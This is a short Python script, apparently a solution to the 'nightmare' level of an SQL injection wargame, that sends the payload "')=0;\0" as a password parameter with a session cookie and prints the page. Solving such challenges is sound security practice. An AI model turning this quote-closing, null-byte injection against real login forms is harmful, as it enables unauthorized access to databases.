import requests

url = 'https://los.rubiya.kr/chall/nightmare_be1285a95aa20e8fa154cb977c37fee5.php'

payload = "')=0;\0"

res = requests.get(url, params={
    'pw': payload
}, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

print(res.text)